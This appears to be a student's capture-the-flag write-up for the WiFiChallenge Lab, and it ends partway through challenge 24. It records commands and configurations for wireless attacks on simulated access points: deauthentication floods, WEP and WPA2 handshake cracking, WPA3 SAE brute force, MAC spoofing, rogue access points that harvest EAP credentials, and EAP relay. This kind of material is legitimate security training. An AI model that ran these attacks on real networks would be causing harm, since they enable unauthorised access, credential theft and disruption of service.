# EAC-1-00. Inici

## Basic information

- **Date:** 26/09/2026
- **Objective:** Start the WiFiChallenge Lab VM

---

## Reconnaissance

Commands used:

```
sudo ls /root
```

## Observations:

Several files and shell scripts can be seen. The document we are interested in is flag.txt, which contains the flag for this challenge.

---

## Exploitation

Commands:

```
sudo cat /root/flag.txt
```

---

# EAC-1-01. Canal AP wifi-global

## Basic information

- **Date:** 01/10/2026
- **Objective:** Find the channel of the wifi-global access point (AP)
- **SSID:** wifi-global
- **BSSID:** F0:9F:C2:71:22:17
- **Channel:** `<CHANNEL>`
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
sudo airmon-ng start wlan0

sudo airodump-ng wlan0mon -w ~/wifi/scan --manufacturer --wps --band abg
```

## Observations:

With the commands used, in order, the first one enables monitor mode on the wireless interface wlan0, and with the next one you start scanning the interface to detect access points with their respective information.

---

## Enumeration

What was discovered:

- Connected clients:
	- wifi-corp
	- wifi-corp
	- wifi-regional-tablets
	- wifi-corp-legacy
	- wifi-global
	- wifi-regional
	- wifi-guest
	- MiFibra-5-D6G3
	- WIFI-JUAN
	- wifi-mobile
	- wifi-IT
	- wifi-management
	- `<length: 9>`
	- vodafone7123
	- MOVISTAR_JYG2
	- wifi-old
	- wifi-event

- Notes:
    One of the clients appears as `<length: 9>`, which indicates that this network is hidden but that the SSID is 9 characters long.

The one we are interested in, wifi-global, works on CH `<CHANNEL>`.

---

# EAC-1-02. MAC client wifi-IT

## Basic information

- **Date:** 02/10/2026
- **Objective:** Obtain the MAC address of the wifi-IT client
- **SSID:** wifi-IT
- **BSSID:** F0:9F:C2:1A:CA:25
- **Channel:** 11
- **Encryption:** WPA3

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w ~/wifi/scan --manufacturer --wps --band abg

sudo airodump-ng wlan0mon -w ~/wifi/scanch11 --manufacturer --wps -c11
```

## Observations:

The wifi-IT network operates on CH 11 with BSSID F0:9F:C2:1A:CA:25.

---

## Enumeration

What was discovered:

By matching the BSSID F0:9F:C2:1A:CA:25 in the clients table, we see that the MAC address of the device connected to the wifi-IT network is `<CLIENT_MAC>`.

---

# EAC-1-03. Prove 78:C1:A7:BF:72:46

## Basic information

- **Date:** 02/10/2026
- **Objective:** Find the probe of a MAC address.
- **SSID:** unknown
- **BSSID:** (not associated)
- **Channel:** unknown
- **Encryption:** unknown

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w scam --manufacturer --wps --band abg
```

## Observations:

In this case there is no association with any BSSID. The "probe" is a frame that a WiFi device sends to search for access points. In this case, the station asks whether there is a network called `<PROBED_SSID>` and another one called Jason.

---

## Enumeration

What was discovered:

The station 78:C1:A7:BF:72:46 is looking for the following networks:
- `<PROBED_SSID>`
- Jason

---

# EAC-1-04. ESSID oculto

## Basic information

- **Date:** 02/10/2026
- **Objective:** Obtain the hidden ESSID of an AP
- **SSID:** unknown
- **BSSID:** F0:9F:C2:6A:88:26
- **Channel:** 11
- **Encryption:** OPN

---

## Reconnaissance

Commands used:

```
sudo find / -type f -iname '*rockyou*' 2>/dev/null
```

## Observations:

We found the dictionary at /root/rockyou-top100000.txt

---

## Exploitation

Key steps:
1. Modify the dictionary.
2. Start the wireless interface in monitor mode if it is not already started.
3. Set the monitor mode interface to the relevant channel, 11 in this case.
4. Run the command to search for the SSIDs associated with the given MAC.

Commands:

```
sudo cat /root/rockyou-top100000.txt | awk '{print "wifi-" $1}' > ~/wifi-rockyou.txt

sudo airmon-ng start wlan0 (if it is not started)

sudo iwconfig wlan0mon channel 11

sudo mdk4 wlan0mon p -t F0:9F:C2:6A:88:26 -f ~/wifi-rockyou.txt
```

## Result:

```
SSID length is 9
Trying SSID: wifi-love
Packets sent:      1 - Speed:    1 packets/sec
Trying SSID: wifi-lady
Packets sent:    172 - Speed:  171 packets/sec
Probe Response from target AP with SSID <HIDDEN_SSID>
```

The Probe Response of the given MAC is the SSID `<HIDDEN_SSID>`.

---

## Tips

## Errors or blockers:

The rockyou dictionary file was located in /root instead of /usr/share/wordlists as usual.

---

# EAC-1-05. Flag AP hidden

## Basic information

- **Date:** 04/10/2026
- **Objective:** Obtain the flag of the wifi-free AP
- **SSID:** wifi-free
- **BSSID:** F0:9F:C2:6A:88:26
- **Channel:** 11
- **Encryption:** OPN

---

## Exploitation

Key steps:
1. We create the .conf file with the following content:
```
network={
	ssid="wifi-free"
	key_mgmt=NONE
	scan_ssid=1
}
```
2. We connect to the AP with wpa_supplicant.
3. In another terminal we request an IP address with dhclient.
4. We access the AP IP and try preconfigured credentials such as admin/admin.

Commands:

```
sudo wpa_supplicant -Dnl80211 -iwlan2 -c free.conf

sudo dhclient wlan2 -v
```

## Result:

![](images/challenge05.png)

The IP is 192.168.16.1. We access it through the browser and try admin/admin.

---

# EAC-1-06. Flag AP wifi-guest

## Basic information

- **Date:** 04/10/26
- **Objective:** Obtain the flag of the wifi-guest AP
- **SSID:** wifi-guest
- **BSSID:** F0:9F:C2:71:22:10
- **Channel:** 6
- **Encryption:** OPN

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w scan --manufacturer --wps --band abg

sudo airodump-ng wlan0mon -w wifi/scanc6 --manufacturer --wps -c6
```

## Observations:

With the first one we see all the networks and clients, while with the second command we focus only on those working on channel 6.

We obtain the following information about the wifi-guest network:
- **BSSID:** F0:9F:C2:71:22:10
- **Channel:** 6
- **Encryption:** OPN

---

## Enumeration

What was discovered:

- Connected clients:
	There are 3 clients connected to the wifi-guest network.

![](images/challenge06.1.png)

---

## Exploitation

Key steps:
1. We create the WLAN configuration file:
```
network={
        ssid="wifi-guest"
        key_mgmt=NONE
}
```
2. We change the MAC of our interface to that of a device authorised by the AP with macchanger.
3. We connect to the AP with wpa_supplicant.
4. We request the IP address with dhclient.
5. We extract all the information with airodump and analyse it with Wireshark.
6. We use the username and password found to log in.

Commands:

We leave airodump-ng monitoring so we can use the .cap file afterwards:
```
sudo airodump-ng wlan0mon -w ~/wifi/scanc6 --manufacturer --wps -c6
```

We stop the interface and disable it so we can change the MAC address. Once changed, we enable the interface again:
```
systemctl stop network-manager
ip link set wlan2 down
macchanger -m b0:72:bf:44:b0:49 wlan2
ip link set wlan2 up
```

We connect to the AP:
```
wpa_supplicant -Dnl80211 -iwlan2 -c open.conf
```

We request the IP address from the AP:
```
sudo dhclient -v wlan2
```

## Result:

1. We open the .cap file generated by airodump-ng with Wireshark.
2. To make the search easier we can filter by the "http" protocol.
3. Inside the packet we can see the username and password.

![](images/challenge06.2.png)

---
## Tips

## Errors or blockers:

The login page for authorised clients did not appear. I restarted the VM and, when repeating the steps, it worked.

---

# EAC-1-07. Flag AP wifi-old

## Basic information

- **Date:** 06/10/26
- **Objective:** Obtain the flag of the wifi-old AP
- **SSID:** wifi-old
- **BSSID:** F0:9F:C2:71:22:11
- **Channel:** 3
- **Encryption:** WEP

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w scan --manufacturer --wps --band abg
```

## Observations:

We need to keep the BSSID "F0:9F:C2:71:22:11" and the channel CH "3" to carry out the exploitation.

---

## Exploitation

Key steps:

1. We stop the processes that may interfere with the WiFi tools.

2. We use besside-ng applying the BSSID of the wifi-old network, wlan2 and channel 3 to generate and capture AP traffic and try to find the WEP key. Once the besside-ng log has been generated, we will see the key in the KEY section.

![](images/challenge07.1.png)

3. We create a network configuration file with the network information. IMPORTANT: We must remove the ":" characters from the "wep_key0" parameter so the file is read correctly.
```
network={
  ssid="wifi-old"
  key_mgmt=NONE
  wep_key0=<WEP_KEY>
  wep_tx_keyidx=0
}
```

4. We connect with wpa_supplicant using the network configuration file created.

5. We request an IP address from another terminal with dhclient to obtain the IP address of the AP.

Commands:

```
1. sudo airmon-ng check kill

2. sudo besside-ng -c 3 -b F0:9F:C2:71:22:11 wlan2 -v

3. sudo nano wep.conf

4. sudo wpa_supplicant -D nl80211 -i wlan2 -c wep.conf

5. sudo dhclient wlan2 -v
```

## Result:

![](images/challenge07.3.png)

![](images/challenge07.2.png)

---

## Tips

## Errors or blockers:

Keep in mind that the KEY parameter must be written in the wep file without the ":" separators for it to work.

---

# EAC-1-08. Password AP wifi-mobile

## Basic information

- **Date:** 06/10/26
- **Objective:** Obtain the password of the wifi-mobile AP
- **SSID:** wifi-mobile
- **BSSID:** F0:9F:C2:71:22:12
- **Channel:** 6
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w scan --manufacturer --wps --band abg
```

## Observations:

We need to keep the BSSID "F0:9F:C2:71:22:12" and the channel CH "6" to carry out the exploitation.

---

## Exploitation

Key steps:
1. Save the traffic capture of channel 6 with the available WPS information.

2. With aireplay-ng we send 10 deauthentication frames to the AP to force the client to disconnect and reconnect. This allows us to try to capture the handshake if it reconnects.

3. We try to crack the handshake saved in the traffic capture.

Commands:

```
1. sudo airodump-ng wlan0mon -w wifi/repte9/scan -c 6 --wps

2. sudo aireplay-ng -0 10 -a F0:9F:C2:71:22:12 wlan0mon

3. sudo aircrack-ng wifi/repte9/scan-01.cap -w /root/rockyou-top100000.txt
```

## Result:

![](images/challenge08.png)

---

# EAC-1-09. IP web server wifi-mobile

## Basic information

- **Date:** 06/10/2026
- **Objective:** Find the IP of the web server of the wifi-mobile AP
- **SSID:** wifi-mobile
- **BSSID:** F0:9F:C2:71:22:12
- **Channel:** 6
- **Encryption:** WPA2

---

## Exploitation

Key steps:

1. Use the .cap file generated in the previous section to decrypt the handshake content and obtain information about the server IP address.

2. Analyse the file generated by the decryption with Wireshark.

Commands:

```
1. sudo airdecap-ng -e wifi-mobile -p <PASSWORD> wifi/repte9/scan-01.cap

2. sudo wireshark wifi/repte9/scan-01-dec.cap
```

## Result:

![](images/challenge09.png)

---

# EAC-1-10. Flag server wifi-mobile

## Basic information

- **Date:** 06/10/2026
- **Objective:** Find the flag of the web server of the wifi-mobile AP
- **SSID:** wifi-mobile
- **BSSID:** F0:9F:C2:71:22:12
- **Channel:** 6
- **Encryption:** WPA2

---

## Exploitation

Key steps:

1. We create the network configuration file with the following content:
```
network={
    ssid="wifi-mobile"
    psk="<PASSWORD>"
    scan_ssid=1
    key_mgmt=WPA-PSK
    proto=WPA2
}
```

2. We connect to the network with wpa_supplicant using the configuration file from the previous step.

3. We request an IP address with dhclient and connect to the server IP through the web browser.

4. Using the access cookies from the previous section, which we will find inside our .cap file, we modify the browser cookies and reload the page to gain access.

Commands:

```
sudo wpa_supplicant -Dnl80211 -iwlan3 -c wifi/repte11/psk.conf

sudo dhclient wlan3 -v
```

## Result:

Server IP address:

![](images/challenge10.2.png)

Access cookie:

PHPSESSID=`<COOKIE_VALUE>`

![](images/challenge10.1.png)

---

## Tips

## Errors or blockers:

I did not know how to modify cookies in Mozilla Firefox; it was simply a matter of double-clicking the "value" field.

![](images/challenge10.3.png)

---

# EAC-1-11. Flag 192.168.2.7 wifi-mobile

## Basic information

- **Date:** 06/10/2026
- **Objective:** Get the flag of 192.168.2.7 on the wifi-mobile network
- **SSID:** wifi-mobile
- **BSSID:** F0:9F:C2:71:22:12
- **Channel:** 6
- **Encryption:** WPA2

---

## Exploitation

Key steps:

1. If we have closed the connection, we re-establish it with wpa_supplicant to connect to the wifi-mobile AP.

2. We scan the clients connected to the wlan3 network.

3. We run a curl against the client 192.168.2.7.

Commands:

```
1. sudo wpa_supplicant -Dnl80211 -iwlan3 -c wifi/repte11/psk.conf

2. sudo arp-scan -I wlan3 -l

3. curl 192.168.2.7
```

## Result:

![](images/challenge11.png)

---

# EAC-1-12. Contrasenya wifi-offices

## Basic information

- **Date:** 06/10/26
- **Objective:** Obtain the password of the wifi-offices network
- **SSID:** wifi-offices
- **BSSID:** unknown
- **Channel:** unknown
- **Encryption:** unknown

---

## Exploitation

Key steps:

1. Create the file that will configure a simulated AP to capture the clients that try to connect. We add the following content:
```
interface=wlan1
driver=nl80211
hw_mode=g
channel=1
ssid=wifi-offices
mana_wpaout=hostapd.hccapx
wpa=2
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP CCMP
wpa_passphrase=12345678
```

2. We run the AP with hostapd-mana and wait until the message "P-STA-POSSIBLE-PSK-MISMATCH" appears.

3. With the .hccapx file generated with the client hashes, we try to crack them with hashcat.

Commands:

```
sudo hostapd-mana wifi/repte13/hostapd.conf

sudo hashcat -a 0 -m 22000 hostapd.hccapx /root/rockyou-top100000.txt --force
```

## Result:

![](images/challenge12.1.png)

---

## Tips

## Errors or blockers:

![](images/challenge12.2.png)

I read the hint because it was not working for me; I was getting the message "No hashes loaded".

![](images/challenge12.3.png)

After deleting the first column I got the same message. What fixed it was adding the value 22000 to the command to select the WPA/WPA2 format.

---

# EAC-1-13. Flag web AP wifi-management

## Basic information

- **Date:** 06/10/26
- **Objective:** Find the flag of the wifi-management AP
- **SSID:** wifi-management
- **BSSID:** F0:9F:C2:11:0A:24
- **Channel:** 11
- **Encryption:** WPA3

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w ~/wifi/scan --manufacturer --wps --band abg
```

## Observations:

We will need to see the BSSID of the wifi-management network for a later command.

F0:9F:C2:11:0A:24

---

## Exploitation

Key steps:

1. To be able to use wacker.py we have to move to the folder where it is located. We also have to use the BSSID obtained earlier to find the password. We use it to find the password of the wifi-management network.

2. Once we have the password, we create the network connection file with the following content:
```
network={
     ssid="wifi-management"
     key_mgmt=SAE
     sae_password="<PASSWORD>"
     ieee80211w=2
}
```

3. We connect to the AP with wpa_supplicant using the configuration file.

Commands:

```
./wacker.py --wordlist /root/rockyou-top100000.txt --ssid wifi-management --bssid F0:9F:C2:11:0A:24 --interface wlan2 --freq 2462

sudo wpa_supplicant -Dnl80211 -iwlan2 -c /wifi/repte14/14.conf

sudo dhclient wlan2 -v
```

## Result:

Obtaining the password:

![](images/challenge13.1.png)

Obtaining the IP address:

![](images/challenge13.2.png)

Obtaining the flag:

![](images/challenge13.3.png)

---

## Tips

## Errors or blockers:

I am not sure if I did it right. The tools folder could not be accessed with sudo or in any other way, so I used sudo su.

---

# EAC-1-14. Flag AP wifi-IT

## Basic information

- **Date:** 06/10/26
- **Objective:** Find the flag on the website of the wifi-IT access point (AP)
- **SSID:** wifi-IT
- **BSSID:** F0:9F:C2:1A:CA:25
- **Channel:** 11
- **Encryption:** WPA3

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w ~/wifi/scan --manufacturer --wps --band abg
```

## Observations:

We extract the BSSID F0:9F:C2:1A:CA:25, which we will need later.

---

## Exploitation

Key steps:

1. We create the AP simulation file so that the clients connect to us and we can capture the handshake. The file will contain the following content:
```
interface=wlan1
driver=nl80211
hw_mode=g
channel=11
ssid=wifi-IT
mana_wpaout=hostapd-management.hccapx
wpa=2
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP CCMP
wpa_passphrase=12345678
```

2. We run hostapd-mana to simulate the wifi-IT AP.
3. We run aireplay-ng to send deauthentication frames to the clients connected to the original AP. When the clients try to connect, they will do so to our simulated AP and we will capture the handshakes. With the captured hashes we use hashcat to try to crack them.
4. Once we have the clients' password, we create the file that will contain the configuration to access the original AP with the extracted credentials. The file will contain the following content:
```
network={
     ssid="wifi-IT"
     key_mgmt=SAE
     sae_password="<PASSWORD>"
     ieee80211w=1
}
```

IMPORTANT! The ieee80211w parameter must be 1 in this case, to leave MFP as optional; otherwise it will not work.

5. We run wpa_supplicant to connect as a client to the AP.
6. We run dhclient to obtain the IP address of the AP.

Commands:

```
2. sudo hostapd-mana wifi/repte15/hostapd-sae.conf

3. sudo aireplay-ng wlan0mon -0 0 -a F0:9F:C2:1A:CA:25 -c 10:F9:6F:AC:53:52

4. sudo hashcat -a 0 -m 22000 hostapd-management.hccapx /root/rockyou-top100000.txt --force

5. sudo wpa_supplicant -Dnl80211 -iwlan1 -c /wifi/repte15/15.conf

6. sudo dhclient wlan1 -v
```

## Result:

Obtaining the password:

![](images/challenge14.1.png)

Obtaining the IP address:

![](images/challenge14.3.png)

Obtaining the flag:

![](images/challenge14.2.png)

---

## Tips

## Errors or blockers:

The hint for the network configuration file is incorrect in the ieee80211w field: it is 1, not 2.

---

# EAC-2-15. Domini wifi-regional

## Basic information

- **Date:** 06/10/26
- **Objective:** Find the domain of the users of the wifi-regional network
- **SSID:** wifi-regional
- **BSSID:** F0:9F:C2:71:22:16
- **Channel:** 44
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w wifi/scanc15 -c 44 --wps
```

## Observations:

We filter by "eap" to find the frames with this protocol. This way we verify that we have captured what we are interested in.

![](images/challenge15.1.png)

---

## Enumeration

Key steps:
1. We scan the channel where the wifi-regional network is located, in this case CH 44.
2. We verify with Wireshark that the EAP protocol has been recorded.
3. We dump the information from the .cap file created during the scan into the wifi_db.py tool and generate a database with the information from the records.
4. With sqlitebrowser we open the generated database and analyse it.

What was discovered:

We keep the BSSID of the network we are investigating, in this case F0:9F:C2:71:22:16.

![](images/challenge15.2.png)

We see the BSSIDs of the networks and the MACs of the connected clients, and we can check the domains of each client.

![](images/challenge15.3.png)

Commands:

```
sudo wireshark wifi/scanc15-04.cap

python3 wifi_db.py -d wifichallenge.SQLITE /home/user/wifi/scanc15-04.cap

sudo sqlitebrowser tools/wifi_db/wifichallenge.SQLITE
```

Result:

We see that the domain of the wifi-regional network is `<DOMAIN>`.

---

## Tips

## Errors or blockers:

During several airodump-ng scans the "eap" filters did not appear. After leaving it running for a good while, it was able to record them.

Afterwards I had to run the wifi_db.py tool several times because sometimes it took the information from the .cap file in parts or incompletely, and during the analysis with sqlitebrowser a lot of information was missing that did appear in Wireshark.

---

# EAC-2-16. Email of Certificate

## Basic information

- **Date:** 06/10/2026
- **Objective:** Find the email address of the server certificate.
- **SSID:** wifi-regional
- **BSSID:** F0:9F:C2:71:22:16
- **Channel:** 44
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
bash pcapFilter.sh -f /home/user/wifi/scanc15-04.cap -C
```

## Observations:

We use the same traffic capture file from the previous section to obtain the certificates with the pcapFilter tool.

All the certificates contain a lot of information; we have to look in the "emailAddress" field.

![](images/challenge16.png)

In this case the address is `<EMAIL_ADDRESS>`.

---

# EAC-2-17. EAP method supported

## Basic information

- **Date:** 06/10/26
- **Objective:** Find the EAP method supported by the wifi-global AP
- **SSID:** wifi-global
- **BSSID:** F0:9F:C2:71:22:17
- **Channel:** 44
- **Encryption:** WPA2

---

## Reconnaissance

## Observations:

![](images/challenge17.png)

## Result:

In challenge 15 you can see the EAP protocol, which is `<EAP_METHOD>`.

---

# EAC-2-18. Juan's Flag on wifi-corp

## Basic information

- **Date:** 07/10/26
- **Objective:** Find the flag of the user Juan on the website of the wifi-corp AP
- **SSID:** wifi-corp
- **BSSID 1:** F0:9F:C2:71:22:1A
- **BSSID 2:** F0:9F:C2:71:22:15
- **Channel:** 44
- **Encryption:** WPA 2

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w ~/wifi/scan --manufacturer --wps --band abg
```

## Observations:

We obtain the information of the wifi-corp network.

---

## Exploitation

Key steps:
1. We create certificates with eaphammer.
2. We bring up a Rogue AP with eaphammer applying the relevant configuration. It is important to set the corresponding CH, 44 in this case.
3. We scan channel 44 with airodump to see the APs and the clients connected to them, and thus obtain the MAC addresses.
4. We prepare several terminals; we will need 4, 2 for each client, since if the client disconnects from one AP it will try to connect to the other instead of ours. So we have to run 4 deauthentications at the same time.
5. The clients will connect to our Rogue AP. At this point we obtain the username and hash of juan.tr.
6. We pass the hash through hashcat using the rockyou dictionary and we will obtain the user's password.
7. We create the configuration file to connect to the AP with the wpa_supplicant tool. The file must contain the following content:
```
network={
    ssid="wifi-corp"
    key_mgmt=WPA-EAP
    eap=PEAP
    identity="CONTOSO\juan.tr"
    password="<PASSWORD>"
    phase1="peaplabel=0"
    phase2="auth=MSCHAPV2"
    ca_cert="/etc/ssl/certs/ca-certificates.crt"
}
```

8. We connect with wpa_supplicant while obtaining the IP address with dhclient.
9. We access through the web browser and log in with the credentials.

Commands:

```
python3 ./eaphammer --cert-wizard

python3 ./eaphammer -i wlan3 --auth wpa-eap --essid wifi-corp --creds --negotiate balanced --channel44

sudo airodump-ng wlan0mon -w ~/wifi/scanc44corp -c 44 --wps

echo '<NETNTLM_HASH>' > hashcat.5500

hashcat -a 0 -m 5500 hashcat.5500 /root/rockyou-top100000.txt --force

sudo wpa_supplicant -Dnl80211 -i wlan3 -c 18.conf

sudo dhclient wlan3 -v
```

Client disconnection commands:

```
sudo aireplay-ng -0 0 -a F0:9F:C2:71:22:1A wlan0mon -c 64:32:A8:07:6C:40

sudo aireplay-ng -0 0 -a F0:9F:C2:71:22:15 wlan0mon -c 64:32:A8:07:6C:40

sudo aireplay-ng -0 0 -a F0:9F:C2:71:22:1A wlan1mon -c 64:32:A8:BA:6C:41

sudo aireplay-ng -0 0 -a F0:9F:C2:71:22:15 wlan1mon -c 64:32:A8:BA:6C:41
```

## Result:

Clients connecting to the Rogue AP:

![](images/challenge18.2.png)

Obtaining the password: `<PASSWORD>`

![](images/challenge18.1.png)

Obtaining the flag:

Username: CONTOSO\juan.tr
Password: `<PASSWORD>`

![](images/challenge18.3.png)

---

## Tips

## Errors or blockers:

While trying to get the clients to connect to the Rogue AP, they did not do so because it was communicating on channel 1 instead of 44. This is fixed by adding the --channel 44 parameter to the eaphammer command.

---

# EAC-2-19 CONTOSO\test flag wifi-corp

## Basic information

- **Date:** 07/10/26
- **Objective:** Obtain the flag of CONTOSO\test from the wifi-corp AP
- **SSID:** wifi-corp
- **BSSID 1:** F0:9F:C2:71:22:1A
- **BSSID 2:** F0:9F:C2:71:22:15
- **Channel:** 44
- **Encryption:** WPA 2

---

## Exploitation

Key steps:
1. We save the username CONTOSO\test in a file.
2. With python2 we run air-hammer using the parameters for the wlan3 interface, the wifi-corp network and the files for the password and username.
3. Once we have obtained the credentials, we create the configuration file to connect with wpa_supplicant to the wifi-corp AP. The content must be the following:
```
network={
    ssid="wifi-corp"
    key_mgmt=WPA-EAP
    eap=PEAP
    identity="CONTOSO\test"
    password="<PASSWORD>"
    phase1="peaplabel=0"
    phase2="auth=MSCHAPV2"
    ca_cert="/etc/ssl/certs/ca-certificates.crt"
}
```

4. Once we are connected to the AP, we obtain the IP address with dhclient.
5. We access the IP address with a web browser and use the credentials to log in and obtain the flag.

Commands:

```
python2 ./air-hammer.py -i wlan3 -e wifi-corp -p /root/rockyou-top100000.txt -u test.user

sudo wpa_supplicant -Dnl80211 -i wlan3 -c 19.conf

sudo dhclient wlan3 -v
```

## Result:

Obtaining the credentials:

```
[!] VALID CREDENTIALS: CONTOSO\test:<PASSWORD>
```

Obtaining the flag:

![](images/challenge19.png)

---

# EAC-2-20. Flag user wifi-corp

## Basic information

- **Date:** 07/10/26
- **Objective:** Obtain the flag of the user with password 12345678 on the wifi-corp AP
- **SSID:** wifi-corp
- **BSSID 1:** F0:9F:C2:71:22:1A
- **BSSID 2:** F0:9F:C2:71:22:15
- **Channel:** 44
- **Encryption:** WPA 2

---

## Exploitation

Key steps:

1. We create the file that will contain the possible usernames.
2. We run air-hammer specifying the wlan, the wifi-corp network, the password and the file containing the usernames until it finds a match.
3. Once it finds the match, we obtain the username associated with the password and create the .conf file that we will use to connect to the wifi-corp AP. The content of the file must be the following:
```
network={
    ssid="wifi-corp"
    key_mgmt=WPA-EAP
    eap=PEAP
    identity="CONTOSO\<USERNAME>"
    password="12345678"
    phase1="peaplabel=0"
    phase2="auth=MSCHAPV2"
    ca_cert="/etc/ssl/certs/ca-certificates.crt"
}
```

4. We run wpa_supplicant to connect to the AP and run dhclient to find the IP address.
5. Once we have the IP address, we access it through the browser and use the credentials to obtain the flag.

Commands:

```
python2 ./air-hammer.py -i wlan4 -e wifi-corp -P 12345678 -u /home/user/top-usernames-shortlist-contoso.txt

sudo wpa_supplicant -Dnl80211 -i wlan3 -c 20.conf

sudo dhclient wlan3 -v
```

## Result:

Obtaining the username:

```
[!] VALID CREDENTIALS: CONTOSO\<USERNAME>:12345678
```

Obtaining the flag:

![](images/challenge20.png)

---

# EAC-2-21. Flag wifi-regional-tablets

## Basic information

- **Date:** 07/10/26
- **Objective:** Obtain the flag of the wifi-regional-tablets AP
- **SSID:** wifi-regional-tablets
- **BSSID:** F0:9F:C2:7A:33:28
- **Channel:** 44
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w ~/wifi/scan21 -c 44 --wps
```

## Observations:

![](images/challenge21.1.png)

---

## Enumeration

What was discovered:

- Connected clients:
	- 64:32:A8:BD:64:54
	- 64:32:A8:A9:DE:55

---

## Exploitation

Key steps:
1. We change the MAC address of wlan1 with macchanger.
2. We create the Rogue AP configuration file for the berate_ap tool. It is important to apply the channel on which the wifi-regional-tablets AP operates, in this case 44. The content of the configuration file will be the following:
```
network={
  ssid="wifi-regional-tablets"
  scan_ssid=1
  key_mgmt=WPA-EAP
  identity=""
  anonymous_identity=""
  password=""
  eap=PEAP
  phase1="crypto_binding=0 peaplabel=0"
  phase2="auth=MSCHAPV2"
  bssid_blacklist=F0:9F:C2:00:00:00
}
```

3. We run wpa_sycophant to connect to the legitimate AP using the credentials of a client that connects to our Rogue AP.
4. We run aireplay-ng to force the clients to deauthenticate so that they reconnect to our Rogue AP.
5. Once connected, we can see the IP address of the AP and access it to get the flag.

Commands:

```
sudo ip link set wlan1 down

sudo macchanger -m F0:9F:C2:00:00:00 wlan1

sudo ip link set wlan1 up

./berate_ap --eap --mana-wpe --wpa-sycophant --mana-credout outputMana.log -c 44 wlan1 lo wifi-regional-tablets

./wpa_sycophant.sh -c wpa_sycophant_example.conf -i wlan3

sudo aireplay-ng -0 0 wlan0mon -a F0:9F:C2:7A:33:28 -c 64:32:A8:A9:DE:55

sudo arp-scan -I wlan3 -l
```

## Result:

Obtaining the flag:

![](images/challenge21.2.png)

---

## Tips

## Errors or blockers:

The client 64:32:A8:A9:DE:55 worked; with 64:32:A8:BD:64:54 it did not.

---

# EAC-2-22. Flag wifi-regional

## Basic information

- **Date:** 07/10/26
- **Objective:** Find the flag of the wifi-regional AP
- **SSID:** wifi-regional
- **BSSID:** F0:9F:C2:71:22:16
- **Channel:** 44
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w wifi/scan22 -c 44 --wps
```

## Observations:

![](images/challenge22.1.png)

---

## Exploitation

Key steps:

1. We prepare the interface of the 1st Rogue AP by changing its MAC address to one that is easy to distinguish from the rest, in this case: F0:9F:C2:00:00:00
2. We create the wpa_sycophant configuration file. It must point to the "wifi-regional" network and we must add the Rogue AP in bssid_blacklist so that we do not connect to it. The content of the file must be the following:
```
network={
  ssid="wifi-regional"
  ## The SSID you would like to relay and authenticate against.
  scan_ssid=1
  key_mgmt=WPA-EAP
  ## Do not modify
  identity=""
  anonymous_identity=""
  password=""
  ## This initialises the variables for me.
  ## -------------
  eap=PEAP
  phase1="crypto_binding=0 peaplabel=0"
  phase2="auth=MSCHAPV2"
  ## Dont want to connect back to ourselves, so add your rogue BSSID here.
  bssid_blacklist=F0:9F:C2:00:00:00
}
```

3. We bring up the 1st Rogue AP with berate_ap, which will lure the client by impersonating "wifi-regional-tablets".
4. We bring up the 2nd Rogue AP, which will take the information of the client that connects to the 1st Rogue AP and then, impersonating it, connect to the legitimate "wifi-regional" network.
5. We run aireplay-ng to deauthenticate the client and steal its credentials as soon as it connects to our 1st Rogue AP.
6. With dhclient we request an IP address to see the server IP and thus access it through the browser.

Commands:

```
1.
sudo ip link set wlan1 down
sudo macchanger -m F0:9F:C2:00:00:00 wlan1
sudo ip link set wlan1 up

3.
./berate_ap --eap --mana-wpe --wpa-sycophant --mana-credout outputMana.log wlan1 lo wifi-regional-tablets

4.
/wpa_sycophant.sh -c wpa_sycophant_example.conf -i wlan3

5.
sudo aireplay-ng -0 0 wlan0mon -a F0:9F:C2:7A:33:28 -c 64:32:a8:a9:de:55

6.
dhclient wlan3 -v
```

## Result:

Connectivity of the Rogue AP (wpa_sycophant) that impersonates the client to the legitimate wifi-regional AP:

![](images/challenge22.3.png)

Obtaining the flag:

![](images/challenge22.2.png)

---

## Tips

## Errors or blockers:

I had got stuck because I did not really understand the role of each Rogue AP, nor why the client they were trying to deauthenticate was the wifi-regional-tablets one and not the wifi-regional one. I had been trying to get the wifi-regional client to connect, but it never managed to connect because it did not accept the Rogue AP certificate.

---

# EAC-2-23. Password RogueAP

## Basic information

- **Date:** 09/10/26
- **Objective:** Find the password of the user of the wifi-global Rogue AP.
- **SSID:** wifi-global
- **BSSID:** F0:9F:C2:71:22:17
- **Channel:** 44
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w ~/wifi/scan22 -c 44 --wps
```

## Observations:

![](images/challenge23.1.png)

---

## Exploitation

Key steps:
1. With eaphammer we bring up a Rogue AP with the network name "Wifi-Restaurant" so that the client looking for this network connects to the fake one.
2. We deauthenticate the client with aireplay-ng and capture its credentials from the Rogue AP.

Commands:

```
killall dnsmasq

./eaphammer --essid WiFi-Restaurant --interface wlan4 --captive-portal

sudo aireplay-ng -0 0 wlan0mon -a F0:9F:C2:71:22:17 -c 64:32:A8:BC:53:51
```

## Result:

![](images/challenge23.2.png)

---

# EAC-2-24. Flag wifi-regional after

## Basic information

- **Date:** 09/10/26
- **Objective:** Flag of wifi-regional with the credentials from the previous challenge.
- **SSID:** wifi-regional
- **BSSID:** F0:9F:C2:71:22:16
- **Channel:** 44
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w ~/wifi/scan22 -c 44 --wps
```

## Observations:

![](images/challenge24.1.png)

---

